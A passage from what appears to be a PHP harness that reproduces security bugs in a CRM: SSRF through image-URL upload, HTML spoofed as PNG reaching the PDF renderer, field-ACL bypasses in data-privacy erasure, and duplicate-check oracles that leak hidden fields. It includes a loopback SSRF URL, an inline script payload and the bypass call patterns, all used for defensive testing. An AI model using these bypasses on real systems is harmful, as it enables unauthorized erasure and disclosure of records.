        $countAllAttachments = static fn (): int => (int) $em->getSqlExecutor()
            ->execute('SELECT COUNT(*) FROM attachment')
            ->fetchColumn();

        // Control P0_ssrf: internal loopback URL MUST be rejected before any HTTP call (raw SQL catches soft-deleted rows too).
        $reqCountBeforeSsrf = $httpRequestCount;
        $attCountBeforeSsrf = $countAllAttachments();
        $p0SsrfBlocked = false;
        try {
            $ssrfAtt = $uploadUrlService->uploadImage('http://127.0.0.1/internal.png', $avatarFieldData);
            $createdAttachmentIds[] = $ssrfAtt->getId();
        } catch (Forbidden) {
            $p0SsrfBlocked = true;
        }
        $p0SsrfOk = $p0SsrfBlocked
            && $httpRequestCount === $reqCountBeforeSsrf
            && $countAllAttachments() === $attCountBeforeSsrf;

        // Control P0_fieldAcl: non-image field (Task.description) MUST be rejected before any HTTP call.
        $reqCountBeforeField = $httpRequestCount;
        $attCountBeforeField = $countAllAttachments();
        $p0FieldBlocked = false;
        try {
            $badFieldAtt = $uploadUrlService->uploadImage(
                $cleanUrl,
                new AttachmentFieldData('description', Task::ENTITY_TYPE, null),
            );
            $createdAttachmentIds[] = $badFieldAtt->getId();
        } catch (Forbidden) {
            $p0FieldBlocked = true;
        }
        $p0FieldOk = $p0FieldBlocked
            && $httpRequestCount === $reqCountBeforeField
            && $countAllAttachments() === $attCountBeforeField;

        /**
         * Probes one valid-PNG URL vector end-to-end: uploadImage() -> persisted name/type -> copy() -> Dompdf.
         *
         * @param non-empty-string $url
         * @return array{
         *   ok: bool,
         *   uploadError: ?string,
         *   threwErrorSilent: bool,
         *   persistedName: ?string,
         *   persistedType: ?string,
         *   nameNormalized: bool,
         *   copyOk: bool,
         *   copyError: ?string,
         *   dompdfOk: bool
         * }
         */
        $probeValidPngUrl = static function (
            string $url,
            bool $allowBadImageUploadError = false,
            bool $allowPdoOverflow = false,
        ) use (
            $uploadUrlService,
            $avatarFieldData,
            $copyService,
            $imageSourceProvider,
            $fileStorageManager,
            $em,
            $validPngBytes,
            $expectedDataUri,
            &$createdAttachmentIds,
        ): array {
            $uploadError = null;
            $threwErrorSilent = false;
            $persistedName = null;
            $persistedType = null;
            $nameNormalized = false;
            $copyOk = false;
            $copyError = null;
            $dompdfOk = false;

            if ($url === '') {
                throw new RuntimeException('BUG-51 probe URL must be non-empty.');
            }

            try {
                $uploaded = $uploadUrlService->uploadImage($url, $avatarFieldData);
                $createdAttachmentIds[] = $uploaded->getId();
            } catch (EspoErrorSilent $e) {
                if (!$allowBadImageUploadError || !str_contains($e->getMessage(), 'Bad image data.')) {
                    throw $e;
                }

                return [
                    'ok' => false,
                    'uploadError' => $e::class . ': ' . $e->getMessage(),
                    'threwErrorSilent' => true,
                    'persistedName' => null,
                    'persistedType' => null,
                    'nameNormalized' => false,
                    'copyOk' => false,
                    'copyError' => null,
                    'dompdfOk' => false,
                ];
            } catch (\PDOException $e) {
                $sqlState = (string) ($e->errorInfo[0] ?? $e->getCode());
                $driverCode = isset($e->errorInfo[1]) && is_numeric($e->errorInfo[1]) ? (int) $e->errorInfo[1] : 0;
                $isLengthOverflow = $sqlState === '22001'
                    || $driverCode === 1406
                    || str_contains($e->getMessage(), 'Data too long');
                if (!$allowPdoOverflow || !$isLengthOverflow) {
                    throw $e;
                }

                return [
                    'ok' => false,
                    'uploadError' => $e::class . ': ' . $e->getMessage(),
                    'threwErrorSilent' => false,
                    'persistedName' => null,
                    'persistedType' => null,
                    'nameNormalized' => false,
                    'copyOk' => false,
                    'copyError' => null,
                    'dompdfOk' => false,
                ];
            }

            $reloaded = $em->getRDBRepositoryByClass(Attachment::class)->getById($uploaded->getId());
            if ($reloaded instanceof Attachment) {
                $persistedName = $reloaded->getName();
                $persistedType = $reloaded->getType();
            }

            $nameStr = is_string($persistedName) ? $persistedName : '';
            $nameNormalized = $nameStr !== ''
                && strlen($nameStr) <= 255
                && !str_contains($nameStr, '?')
                && !str_contains($nameStr, '://')
                && str_ends_with(strtolower($nameStr), '.png')
                && $persistedType === 'image/png';

            try {
                $copied = $copyService->copy($uploaded->getId(), $avatarFieldData);
                $createdAttachmentIds[] = $copied->getId();
                $copiedBytes = $fileStorageManager->getContents($copied);
                $copyOk = $copied->getType() === 'image/png' && $copiedBytes === $validPngBytes;
            } catch (Forbidden|EspoErrorSilent|BadRequest $e) {
                $copyError = $e::class . ': ' . $e->getMessage();
            }

            $dompdfUri = $imageSourceProvider->get($uploaded->getId(), true);
            $dompdfOk = $dompdfUri === $expectedDataUri;

            return [
                'ok' => $nameNormalized && $copyOk && $dompdfOk,
                'uploadError' => $uploadError,
                'threwErrorSilent' => $threwErrorSilent,
                'persistedName' => $persistedName,
                'persistedType' => $persistedType,
                'nameNormalized' => $nameNormalized,
                'copyOk' => $copyOk,
                'copyError' => $copyError,
                'dompdfOk' => $dompdfOk,
            ];
        };

        $v1Query = $probeValidPngUrl($v1QueryUrl, allowBadImageUploadError: false, allowPdoOverflow: false);
        $v2Extless = $probeValidPngUrl($v2ExtlessUrl, allowBadImageUploadError: false, allowPdoOverflow: false);
        $v3CdnTranscode = $probeValidPngUrl($v3CdnTranscodeUrl, allowBadImageUploadError: true, allowPdoOverflow: false);
        $v4LongPresigned = $probeValidPngUrl($v4LongPresignedUrl, allowBadImageUploadError: false, allowPdoOverflow: true);

        // V5: Spoofed HTML body served as image/png MUST be rejected (Forbidden or Bad image data ErrorSilent)
        // with 0 persisted DB rows AND 0 new files left on disk in data/upload.
        $countUploadDirFiles = static function (string $dir): int {
            if (!is_dir($dir)) {
                return 0;
            }
            $entries = scandir($dir);
            if (!is_array($entries)) {
                return 0;
            }
            $n = 0;
            foreach ($entries as $entry) {
                if ($entry !== '.' && $entry !== '..' && is_file($dir . '/' . $entry)) {
                    $n++;
                }
            }

            return $n;
        };
        $attCountBeforeSpoof = $countAllAttachments();
        $uploadCountBeforeSpoof = $countUploadDirFiles($uploadDir);
        $v5RejectedForbidden = false;
        $v5Error = null;
        try {
            $spoofAtt = $uploadUrlService->uploadImage($v5SpoofedHtmlUrl, $avatarFieldData);
            $createdAttachmentIds[] = $spoofAtt->getId();
        } catch (Forbidden) {
            $v5RejectedForbidden = true;
        } catch (EspoErrorSilent $e) {
            if (!str_contains($e->getMessage(), 'Bad image data.')) {
                throw $e;
            }
            $v5RejectedForbidden = true;
            $v5Error = $e::class . ': ' . $e->getMessage();
        }
        $v5PersistedRows = $countAllAttachments() - $attCountBeforeSpoof;
        $v5NewUploadFiles = $countUploadDirFiles($uploadDir) - $uploadCountBeforeSpoof;
        $v5BlockedCleanly = $v5RejectedForbidden && $v5PersistedRows === 0 && $v5NewUploadFiles === 0;

        // V6: Persisted spoofed HTML bytes disguised as .png (e.g. uploaded via attachmentMultiple or
        // unfixed UploadUrlService): Dompdf\ImageSourceProvider::get() loads Attachment without in-memory
        // contents so 10.1.4 skips finfo sniffing and returns data:image/png;base64,<HTML>.
        $v6SpoofDompdfAtt = $em->getRDBRepositoryByClass(Attachment::class)->getNew()
            ->setName('bug51-spoofed-dompdf.png')
            ->setType('image/png')
            ->setRole(Attachment::ROLE_ATTACHMENT)
            ->setTargetField('avatar')
            ->set('relatedType', User::ENTITY_TYPE)
            ->setContents('<html><script>alert(1)</script></html>');
        $em->saveEntity($v6SpoofDompdfAtt);
        $createdAttachmentIds[] = $v6SpoofDompdfAtt->getId();
        $v6DompdfUri = $imageSourceProvider->get($v6SpoofDompdfAtt->getId(), false);
        $v6DompdfBlockedSpoof = $v6DompdfUri === null;
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $createdAttachmentIds): void {
                foreach ($createdAttachmentIds as $attId) {
                    $att = $em->getEntityById(Attachment::ENTITY_TYPE, $attId);
                    if ($att !== null) {
                        $em->removeEntity($att);
                    }
                }
            },
            static function () use ($uploadDir, $uploadFilesBefore): void {
                if (!is_dir($uploadDir)) {
                    return;
                }
                $entries = scandir($uploadDir);
                if (!is_array($entries)) {
                    return;
                }
                foreach ($entries as $entry) {
                    if ($entry === '.' || $entry === '..' || isset($uploadFilesBefore[$entry])) {
                        continue;
                    }
                    $fullPath = $uploadDir . '/' . $entry;
                    if (is_file($fullPath)) {
                        @unlink($fullPath);
                    }
                }
            },
        );
    }

    $httpOptsSafe = $capturedHttpOptions !== [];
    foreach ($capturedHttpOptions as $opt) {
        if (
            $opt->redirect->allow !== false
            || $opt->internalHostRestriction->restrict !== true
            || $opt->stream !== true
            || $opt->protocols !== [HttpClientProtocol::https, HttpClientProtocol::http]
        ) {
            $httpOptsSafe = false;
            break;
        }
    }

    $controlsOk = $p0Ok && $p0SsrfOk && $p0FieldOk && $httpOptsSafe;
    $anyVectorReproduced = !$v1Query['ok']
        || !$v2Extless['ok']
        || !$v3CdnTranscode['ok']
        || !$v4LongPresigned['ok']
        || !$v5BlockedCleanly
        || !$v6DompdfBlockedSpoof;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($anyVectorReproduced) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_51_ID,
        'status' => $status,
        'expected' => 'Clean URL control succeeds (DB + copy() + Dompdf), SSRF loopback URL and non-image Task.description '
            . 'are blocked with Forbidden before HTTP; query-string (V1), extensionless (V2), CDN transcoded uppercase MIME (V3), '
            . 'and >255-byte presigned CDN URLs (V4) all persist normalized <=255-byte .png filenames so Attachment\Service::copy() '
            . 'and Dompdf\ImageSourceProvider::get() succeed; spoofed HTML payload served as image/png (V5) is rejected with Forbidden '
            . 'and 0 persisted rows; persisted spoofed HTML bytes disguised as .png (V6) return null from Dompdf\ImageSourceProvider::get().',
        'actual' => sprintf(
            'ctrls(clean=%s%s, ssrf=%s, fieldAcl=%s, httpOpts=%s); V1_query=%s(norm=%s,copy=%s,pdf=%s); '
            . 'V2_extless=%s(norm=%s,copy=%s,pdf=%s); V3_cdnMime=%s(errSilent=%s,norm=%s,pdf=%s); '
            . 'V4_long255=%s(upErr=%s,norm=%s,pdf=%s); V5_spoofHtml=%s(forb=%s,rows=%d,disk=%d); V6_dompdfSpoof=%s.',
            $p0Ok ? 'YES' : 'NO',
            $p0Error !== null ? "({$p0Error})" : '',
            $p0SsrfOk ? 'YES' : 'NO',
            $p0FieldOk ? 'YES' : 'NO',
            $httpOptsSafe ? 'YES' : 'NO',
            $v1Query['ok'] ? 'OK' : 'FAIL',
            $v1Query['nameNormalized'] ? 'Y' : 'N',
            $v1Query['copyOk'] ? 'Y' : 'N',
            $v1Query['dompdfOk'] ? 'Y' : 'N',
            $v2Extless['ok'] ? 'OK' : 'FAIL',
            $v2Extless['nameNormalized'] ? 'Y' : 'N',
            $v2Extless['copyOk'] ? 'Y' : 'N',
            $v2Extless['dompdfOk'] ? 'Y' : 'N',
            $v3CdnTranscode['ok'] ? 'OK' : 'FAIL',
            $v3CdnTranscode['threwErrorSilent'] ? 'Y' : 'N',
            $v3CdnTranscode['nameNormalized'] ? 'Y' : 'N',
            $v3CdnTranscode['dompdfOk'] ? 'Y' : 'N',
            $v4LongPresigned['ok'] ? 'OK' : 'FAIL',
            $v4LongPresigned['uploadError'] !== null ? 'Y' : 'N',
            $v4LongPresigned['nameNormalized'] ? 'Y' : 'N',
            $v4LongPresigned['dompdfOk'] ? 'Y' : 'N',
            $v5BlockedCleanly ? 'BLOCKED' : 'REPRO',
            $v5RejectedForbidden ? 'Y' : 'N',
            $v5PersistedRows,
            $v5NewUploadFiles,
            $v6DompdfBlockedSpoof ? 'BLOCKED' : 'REPRO',
        ),
        'evidence' => [
            'p0Ok' => $p0Ok,
            'httpOptsSafe' => $httpOptsSafe,
            'v5NewUploadFiles' => $v5NewUploadFiles,
            'p0Error' => $p0Error,
            'p0SsrfOk' => $p0SsrfOk,
            'p0FieldOk' => $p0FieldOk,
            'v1Query' => $v1Query,
            'v2Extless' => $v2Extless,
            'v3CdnTranscode' => $v3CdnTranscode,
            'v4LongPresigned' => $v4LongPresigned,
            'v5RejectedForbidden' => $v5RejectedForbidden,
            'v5PersistedRows' => $v5PersistedRows,
            'v5Error' => $v5Error,
            'v5BlockedCleanly' => $v5BlockedCleanly,
            'v6DompdfBlockedSpoof' => $v6DompdfBlockedSpoof,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-52:
 *   `Tools\DataPrivacy\Erasor::erase()` only checks `$this->acl->getScopeForbiddenFieldList($entityType, Table::ACTION_EDIT)`
 *   and never validates `$fieldUtil->getActualAttributeList($entityType, $field)` against
 *   `$this->acl->getScopeForbiddenAttributeList($entityType, Table::ACTION_EDIT)`.
 *   This creates a bidirectional composite-field edit ACL bypass for `personName` and `address` fields:
 *   - V1 (`Contact.lastName: edit=no`): passing `$fieldList = ['name']` bypasses field ACL and erases `lastName` to NULL.
 *   - V2 (`Contact.name: edit=no`, Role UI default): passing `$fieldList = ['lastName']` bypasses field ACL and erases `lastName`.
 *   - V3 (`Contact.addressStreet: edit=no`): passing `$fieldList = ['address']` bypasses field ACL and erases `addressStreet`.
 *   - V4 (`Contact.address: edit=no`, Role UI default): passing `$fieldList = ['addressStreet']` bypasses field ACL and erases `addressStreet`.
 *
 * @return array<string, mixed>
 */
function runBug52DataPrivacyErasorCompositeFieldEditAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_52_ID];
    $password = 'Bug52Pass123!';
    $userNames = [
        'subName' => 'repro_bug52_deny_lastname',
        'parentName' => 'repro_bug52_deny_name',
        'subAddr' => 'repro_bug52_deny_addrstreet',
        'parentAddr' => 'repro_bug52_deny_address',
    ];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    /** @var list<string> $createdUserIds */
    $createdUserIds = [];
    /** @var list<string> $createdContactIds */
    $createdContactIds = [];

    try {
        $contactEditRoleData = [
            Contact::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_ALL,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ];

        $makeRoleUser = static function (string $uName, string $forbiddenField) use (
            $setupApp,
            $password,
            $contactEditRoleData,
            &$createdUserIds,
        ): User {
            $u = reproCreateRegularUserWithRole(
                $setupApp,
                $uName,
                $password,
                $contactEditRoleData,
                [
                    'dataPrivacyPermission' => Table::LEVEL_YES,
                    Role::FIELD_FIELD_DATA => (object) [
                        Contact::ENTITY_TYPE => (object) [
                            $forbiddenField => (object) [
                                Table::ACTION_READ => Table::LEVEL_YES,
                                Table::ACTION_EDIT => Table::LEVEL_NO,
                            ],
                        ],
                    ],
                ],
            );
            $createdUserIds[] = $u->getId();

            return $u;
        };

        $makeRoleUser($userNames['subName'], 'lastName');
        $makeRoleUser($userNames['parentName'], 'name');
        $makeRoleUser($userNames['subAddr'], 'addressStreet');
        $makeRoleUser($userNames['parentAddr'], 'address');

        $seedContact = static function (string $tag) use ($em, &$createdContactIds): string {
            $c = $em->createEntity(Contact::ENTITY_TYPE, [
                'firstName' => "First{$tag}",
                'lastName' => "ProtectedLast{$tag}",
                'addressStreet' => "123 Secret Street {$tag}",
                'addressCity' => "SecretCity{$tag}",
                'description' => "ErasableNote{$tag}",
            ]);
            $createdContactIds[] = $c->getId();

            return $c->getId();
        };

        $ctrlContactId = $seedContact('Ctrl');
        $v1ContactId = $seedContact('V1');
        $v2ContactId = $seedContact('V2');
        $v3ContactId = $seedContact('V3');
        $v4ContactId = $seedContact('V4');

        $appSubName = reproBootAuthenticatedApp($applicationParams, $userNames['subName'], $password);
        $appParentName = reproBootAuthenticatedApp($applicationParams, $userNames['parentName'], $password);
        $appSubAddr = reproBootAuthenticatedApp($applicationParams, $userNames['subAddr'], $password);
        $appParentAddr = reproBootAuthenticatedApp($applicationParams, $userNames['parentAddr'], $password);

        /** @var DataPrivacyErasor $erasorSubName */
        $erasorSubName = $appSubName->getInjectableFactory()->create(DataPrivacyErasor::class);
        /** @var DataPrivacyErasor $erasorParentName */
        $erasorParentName = $appParentName->getInjectableFactory()->create(DataPrivacyErasor::class);
        /** @var DataPrivacyErasor $erasorSubAddr */
        $erasorSubAddr = $appSubAddr->getInjectableFactory()->create(DataPrivacyErasor::class);
        /** @var DataPrivacyErasor $erasorParentAddr */
        $erasorParentAddr = $appParentAddr->getInjectableFactory()->create(DataPrivacyErasor::class);

        // Positive control P0a: erasing an allowed field ('description') succeeds & leaves protected attributes intact.
        $p0aAllowedOk = false;
        $p0aError = null;
        try {
            $erasorSubName->erase(Contact::ENTITY_TYPE, $ctrlContactId, ['description']);
            $reloadedCtrl = $em->getEntityById(Contact::ENTITY_TYPE, $ctrlContactId);
            $p0aAllowedOk = $reloadedCtrl !== null
                && $reloadedCtrl->get('description') === null
                && $reloadedCtrl->get('lastName') === 'ProtectedLastCtrl'
                && $reloadedCtrl->get('addressStreet') === '123 Secret Street Ctrl';
        } catch (Throwable $e) {
            $p0aError = $e::class . ': ' . $e->getMessage();
        }

        // Control P0b: direct match against getScopeForbiddenFieldList MUST throw Forbidden for all 4 roles.
        $checkDirectDeny = static function (
            DataPrivacyErasor $erasor,
            string $contactId,
            string $directField,
            string $attrToCheck,
            string $expectedVal,
        ) use ($em): bool {
            $threwForbidden = false;
            try {
                $erasor->erase(Contact::ENTITY_TYPE, $contactId, [$directField]);
            } catch (Forbidden) {
                $threwForbidden = true;
            }
            $after = $em->getEntityById(Contact::ENTITY_TYPE, $contactId);

            return $threwForbidden && $after !== null && $after->get($attrToCheck) === $expectedVal;
        };

        $p0bDirectSubName = $checkDirectDeny($erasorSubName, $ctrlContactId, 'lastName', 'lastName', 'ProtectedLastCtrl');
        $p0bDirectParentName = $checkDirectDeny($erasorParentName, $ctrlContactId, 'name', 'lastName', 'ProtectedLastCtrl');
        $p0bDirectSubAddr = $checkDirectDeny($erasorSubAddr, $ctrlContactId, 'addressStreet', 'addressStreet', '123 Secret Street Ctrl');
        $p0bDirectParentAddr = $checkDirectDeny($erasorParentAddr, $ctrlContactId, 'address', 'addressStreet', '123 Secret Street Ctrl');
        $p0ControlsOk = $p0aAllowedOk && $p0bDirectSubName && $p0bDirectParentName && $p0bDirectSubAddr && $p0bDirectParentAddr;

        /**
         * Probes one composite-field bypass vector (including multi-field atomicity & sibling invariance).
         *
         * @param list<string> $fieldList
         * @param array<string, string> $expectedIntactAttrs
         * @return array{
         *   threwForbidden: bool,
         *   protectedAfter: array<string, mixed>,
         *   intact: bool,
         *   bypassed: bool
         * }
         */
        $probeBypass = static function (
            DataPrivacyErasor $erasor,
            string $contactId,
            array $fieldList,
            array $expectedIntactAttrs,
        ) use ($em): array {
            $threwForbidden = false;
            try {
                $erasor->erase(Contact::ENTITY_TYPE, $contactId, $fieldList);
            } catch (Forbidden) {
                $threwForbidden = true;
            }

            $after = $em->getEntityById(Contact::ENTITY_TYPE, $contactId);
            /** @var array<string, mixed> $valsAfter */
            $valsAfter = [];
            $intact = $after !== null;
            foreach ($expectedIntactAttrs as $attr => $expectedVal) {
                $actualVal = $after?->get($attr);
                $valsAfter[$attr] = $actualVal;
                if ($actualVal !== $expectedVal) {
                    $intact = false;
                }
            }

            return [
                'threwForbidden' => $threwForbidden,
                'protectedAfter' => $valsAfter,
                'intact' => $intact,
                'bypassed' => !$threwForbidden || !$intact,
            ];
        };

        // V1: lastName edit=no -> erase(['name']); sibling firstName must also stay intact.
        $v1SubViaParentName = $probeBypass(
            $erasorSubName,
            $v1ContactId,
            ['name'],
            ['lastName' => 'ProtectedLastV1', 'firstName' => 'FirstV1'],
        );
        // V2: name edit=no (Role UI default) -> erase(['description', 'lastName']) tests upfront atomicity
        //     (neither allowed 'description' nor forbidden 'lastName'/sibling 'firstName' may be erased).
        $v2ParentViaSubName = $probeBypass(
            $erasorParentName,
            $v2ContactId,
            ['description', 'lastName'],
            ['lastName' => 'ProtectedLastV2', 'firstName' => 'FirstV2', 'description' => 'ErasableNoteV2'],
        );
        // V3: addressStreet edit=no -> erase(['description', 'address']) tests upfront atomicity
        //     (neither allowed 'description' nor 'addressStreet'/sibling 'addressCity' may be erased).
        $v3SubViaParentAddr = $probeBypass(
            $erasorSubAddr,
            $v3ContactId,
            ['description', 'address'],
            ['addressStreet' => '123 Secret Street V3', 'addressCity' => 'SecretCityV3', 'description' => 'ErasableNoteV3'],
        );
        // V4: address edit=no (Role UI default) -> erase(['addressStreet']); sibling addressCity stays intact.
        $v4ParentViaSubAddr = $probeBypass(
            $erasorParentAddr,
            $v4ContactId,
            ['addressStreet'],
            ['addressStreet' => '123 Secret Street V4', 'addressCity' => 'SecretCityV4'],
        );
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $createdContactIds): void {
                foreach ($createdContactIds as $cid) {
                    $c = $em->getEntityById(Contact::ENTITY_TYPE, $cid);
                    if ($c !== null) {
                        $em->removeEntity($c);
                    }
                }
            },
            static function () use ($em, $createdUserIds): void {
                foreach ($createdUserIds as $uid) {
                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $userNames): void {
                foreach ($userNames as $uName) {
                    $role = $em->getRDBRepositoryByClass(Role::class)
                        ->where(['name' => $uName . '_role'])
                        ->findOne();
                    if ($role !== null) {
                        $em->removeEntity($role);
                    }
                }
            },
        );
    }

    $anyBypassed = $v1SubViaParentName['bypassed']
        || $v2ParentViaSubName['bypassed']
        || $v3SubViaParentAddr['bypassed']
        || $v4ParentViaSubAddr['bypassed'];

    if (!$p0ControlsOk) {
        $status = 'ERROR';
    } elseif ($anyBypassed) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_52_ID,
        'status' => $status,
        'expected' => 'Allowed field erase(description) succeeds and direct forbidden field checks throw Forbidden (controls); '
            . 'DataPrivacy\Erasor::erase() must also check actual attributes against getScopeForbiddenAttributeList(ACTION_EDIT) '
            . 'so all 4 bidirectional composite-field edit=no vectors (V1 lastName->name, V2 name->lastName, '
            . 'V3 addressStreet->address, V4 address->addressStreet) throw Forbidden and leave Contact attributes intact.',
        'actual' => sprintf(
            'ctrls(allowDesc=%s%s, dirSubName=%s, dirParName=%s, dirSubAddr=%s, dirParAddr=%s); '
            . 'V1_lastNameViaName=%s(forb=%s,intact=%s); V2_nameViaLastName=%s(forb=%s,intact=%s); '
            . 'V3_streetViaAddr=%s(forb=%s,intact=%s); V4_addrViaStreet=%s(forb=%s,intact=%s).',
            $p0aAllowedOk ? 'YES' : 'NO',
            $p0aError !== null ? "({$p0aError})" : '',
            $p0bDirectSubName ? 'YES' : 'NO',
            $p0bDirectParentName ? 'YES' : 'NO',
            $p0bDirectSubAddr ? 'YES' : 'NO',
            $p0bDirectParentAddr ? 'YES' : 'NO',
            $v1SubViaParentName['bypassed'] ? 'REPRO' : 'BLOCKED',
            $v1SubViaParentName['threwForbidden'] ? 'Y' : 'N',
            $v1SubViaParentName['intact'] ? 'Y' : 'N',
            $v2ParentViaSubName['bypassed'] ? 'REPRO' : 'BLOCKED',
            $v2ParentViaSubName['threwForbidden'] ? 'Y' : 'N',
            $v2ParentViaSubName['intact'] ? 'Y' : 'N',
            $v3SubViaParentAddr['bypassed'] ? 'REPRO' : 'BLOCKED',
            $v3SubViaParentAddr['threwForbidden'] ? 'Y' : 'N',
            $v3SubViaParentAddr['intact'] ? 'Y' : 'N',
            $v4ParentViaSubAddr['bypassed'] ? 'REPRO' : 'BLOCKED',
            $v4ParentViaSubAddr['threwForbidden'] ? 'Y' : 'N',
            $v4ParentViaSubAddr['intact'] ? 'Y' : 'N',
        ),
        'evidence' => [
            'p0aAllowedOk' => $p0aAllowedOk,
            'p0aError' => $p0aError,
            'p0bDirectSubName' => $p0bDirectSubName,
            'p0bDirectParentName' => $p0bDirectParentName,
            'p0bDirectSubAddr' => $p0bDirectSubAddr,
            'p0bDirectParentAddr' => $p0bDirectParentAddr,
            'v1SubViaParentName' => $v1SubViaParentName,
            'v2ParentViaSubName' => $v2ParentViaSubName,
            'v3SubViaParentAddr' => $v3SubViaParentAddr,
            'v4ParentViaSubAddr' => $v4ParentViaSubAddr,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-53:
 *   Duplicate checking has three coupled ACL/information-disclosure vulnerabilities on default metadata:
 *   - Vector A (`Core\Duplicate\Finder::checkByWhere()` L90-111): omits `withStrictAccessControl()`, so
 *     Import duplicate detection acts as a cross-tenant existence oracle over unreadable Contacts (email & name).
 *   - Vector B (`Classes\DuplicateWhereBuilders\General` L50-274): omits field-level `ACTION_READ` checks, so
 *     `POST /Contact` (`emailAddress`, `emailAddressData`, `name`) and `POST /Account` (`name` VARCHAR) let a
 *     user with `read=no, edit=yes` probe hidden field values via HTTP 409 `DuplicateConflict`.
 *   - Vector C (`Modules\Crm\Tools\Lead\ConvertService::processDuplicateCheck()` L89-91, 570-624):
 *     (C1a) runs BEFORE `ACTION_CREATE` checks on both Account-only and Contact-only conversions so a user with
 *           `Account/Contact create=no` triggers HTTP 409 and exfiltrates plaintext `read=no, edit=no` names;
 *     (C1b) even when `create=yes`, omits `prepareEntityForOutput()` and echoes raw `'name' => $e->getName()`
 *           in HTTP 409 JSON for `read=no, edit=no` `Account.name` / `Contact.name` (while valid fixes must
 *           still return both duplicate IDs with redacted/null names);
 *     (C2)  uses raw `$entity->set()` without `filterCreateInput()`, allowing Role-UI-default `read=no, edit=no`
 *           `emailAddress` values to act as a duplicate oracle during Lead conversion.
 *
 * @return array<string, mixed>
 */
function runBug53DuplicateCheckAclBypassAndReadNoExfil(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_53_ID];
    $password = 'Bug53Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    /** @var list<string> $createdImportIds */
    $createdImportIds = [];
    /** @var list<string> $createdAttachmentIds */
    $createdAttachmentIds = [];
    /** @var list<string> $createdLeadIds */
    $createdLeadIds = [];
    /** @var list<string> $createdContactIds */
    $createdContactIds = [];
    /** @var list<string> $createdAccountIds */
    $createdAccountIds = [];
    /** @var list<string> $createdUserIds */
    $createdUserIds = [];

    try {
        // 1. Seed users & roles (strictly disjoint actors per vector + victim + authorized control).
        $victimUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_victim',
            $password,
            [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_OWN,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
        );
        $createdUserIds[] = $victimUser->getId();

        $authUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_auth',
            $password,
            [
                ImportEntity::ENTITY_TYPE => true,
                Lead::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Account::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                'assignmentPermission' => Table::LEVEL_ALL,
            ],
        );
        $createdUserIds[] = $authUser->getId();

        $actorA = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_actor_a',
            $password,
            [
                ImportEntity::ENTITY_TYPE => true,
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_OWN,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                'assignmentPermission' => Table::LEVEL_NO,
            ],
        );
        $createdUserIds[] = $actorA->getId();

        $actorB1 = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_actor_b1',
            $password,
            [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Contact::ENTITY_TYPE => (object) [
                        'emailAddress' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_YES,
                        ],
                    ],
                ],
            ],
        );
        $createdUserIds[] = $actorB1->getId();

        $actorB2 = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug53_actor_b2',
            $password,
            [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Contact::ENTITY_TYPE => (object) [
                        'name' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_YES,
                        ],
                    ],
                ],
            ],
        );
        $createdUserIds[] = $actorB2->getId();

        $actorB3 = reproCreateRegularUserWithRole(
